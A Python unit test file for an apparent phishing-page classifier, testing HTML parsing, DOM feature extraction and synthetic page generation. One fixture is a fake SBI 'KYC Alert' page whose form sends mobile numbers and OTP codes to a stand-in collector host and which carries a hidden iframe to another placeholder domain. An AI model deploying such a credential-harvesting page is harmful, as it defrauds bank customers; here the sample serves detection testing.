"""Unit tests for Stage 2 DOM features, HTML parsing, dataset splitting, and model."""

from __future__ import annotations

from transformers import AutoConfig

from page_classifier.constants import DOM_FEATURE_NAMES, MAX_SEQ_LEN, NUM_DOM_FEATURES, PAGE_CLASSES
from page_classifier.dom_features import (
    PageInput,
    extract_dom_structural_features,
    format_page_text,
    parse_html_to_page_input,
)
from page_classifier.generate_synthetic_pages import generate_synthetic_pages


def test_parse_html_and_dom_features() -> None:
    html = """
    <html>
      <head><title>SBI Account Suspended - KYC Alert</title></head>
      <body>
        <h1>Verify KYC Immediately</h1>
        <form action="https://stealer.icu/collect.php">
          <input type="text" name="mobile" />
          <input type="text" name="otp_code" />
          <button>Verify & Restore Access</button>
        </form>
        <iframe style="display:none" width="0" height="0" src="https://evil.tk/hit"></iframe>
      </body>
    </html>
    """
    page = parse_html_to_page_input("https://sbi-kyc.xyz/login", html, redirect_depth=2)
    assert "SBI Account Suspended" in page.title
    assert page.hidden_iframe_count == 1
    vec = extract_dom_structural_features(page)
    assert len(vec) == NUM_DOM_FEATURES
    assert vec[DOM_FEATURE_NAMES.index("has_otp_or_pin_input")] == 1.0
    assert vec[DOM_FEATURE_NAMES.index("external_form_action")] == 1.0
    assert vec[DOM_FEATURE_NAMES.index("brand_domain_mismatch")] == 1.0
    assert vec[DOM_FEATURE_NAMES.index("is_high_risk_tld")] == 1.0
    text = format_page_text(page)
    assert "TITLE: SBI Account Suspended" in text
    assert "FORMS:" in text


def test_benign_matching_brand_not_flagged_as_mismatch() -> None:
    page = PageInput(
        url="https://accounts.google.com/signin",
        title="Sign in - Google Accounts",
        visible_text="Use your Google Account to sign in. Copyright Google LLC.",
        input_types=["email", "password"],
        input_names=["identifier", "Passwd"],
        form_actions=["/signin/challenge"],
    )
    vec = extract_dom_structural_features(page)
    assert vec[DOM_FEATURE_NAMES.index("brand_domain_mismatch")] == 0.0
    assert vec[DOM_FEATURE_NAMES.index("external_form_action")] == 0.0
    assert vec[DOM_FEATURE_NAMES.index("has_copyright_notice")] == 1.0


def test_synthetic_pages_cover_all_classes() -> None:
    rows = generate_synthetic_pages(per_class=25, seed=9)
    assert len(rows) == 100
    labels = {r["label"] for r in rows}
    assert labels == set(PAGE_CLASSES)
    assert MAX_SEQ_LEN == 192
